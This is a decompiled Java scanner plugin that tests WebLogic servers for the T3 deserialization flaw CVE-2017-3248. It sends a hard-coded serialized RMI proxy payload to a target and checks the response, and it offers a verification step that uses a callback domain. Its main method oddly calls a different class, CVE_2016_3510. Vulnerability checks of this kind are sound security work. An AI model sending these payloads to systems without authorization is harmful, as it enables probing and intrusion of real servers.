/*
 * Decompiled with CFR 0.152.
 */
import com.artplugin.T3Protocol;
import java.net.URL;

public class CVE_2017_3248 {
    private String name = "weblogic T3\u53cd\u5e8f\u5217\u5316(CVE-2017-3248)";
    private String descript = "rmi\u53cd\u5e8f\u5217\u5316\u7ed5\u8fc7\u9ed1\u540d\u5355\u3002";
    private String code = "CVE-2017-3248";

    public String Check(String string) throws Exception {
        String string2 = "aced0005737d00000001001a6a6176612e726d692e72656769737472792e5265676973747279787200176a6176612e6c616e672e7265666c6563742e50726f7879e127da20cc1043cb0200014c0001687400254c6a6176612f6c616e672f7265666c6563742f496e766f636174696f6e48616e646c65723b78707372002d6a6176612e726d692e7365727665722e52656d6f74654f626a656374496e766f636174696f6e48616e646c657200000000000000020200007872001c6a6176612e726d692e7365727665722e52656d6f74654f626a656374d361b4910c61331e03000078707732000a556e696361737452656600093132372e302e302e3100000000000000006ed6d97b00000000000000000000000000000078";
        String[] stringArray = new String[]{"weblogic.jms.common.StreamMessageImpl", "org.apache.commons.collections.functors.InvokerTransformer", "$Proxy", "weblogic.rjvm.ClassTableEntry"};
        URL uRL = new URL(string);
        String string3 = T3Protocol.sendPayload((String)uRL.getHost(), (int)uRL.getPort(), (String)string2, (int)3000);
        for (String string4 : stringArray) {
            if (!string3.contains(string4)) continue;
            return "\u5b58\u5728" + this.name;
        }
        return "\u672a\u53d1\u73b0" + this.name;
    }

    public String Verify(String target, String callbackDomain) throws Exception {
        return com.artplugin.T3Verify.verify(target, callbackDomain, this.name, new String[]{"10.3.6.0", "12.1.2.0", "12.1.3.0", "12.2.1.0"});
    }

    public static void main(String[] stringArray) throws Exception {
        CVE_2016_3510 cVE_2016_3510 = new CVE_2016_3510();
        String string = cVE_2016_3510.Check("http://127.0.0.1:7001");
        System.out.println(string);
    }
}
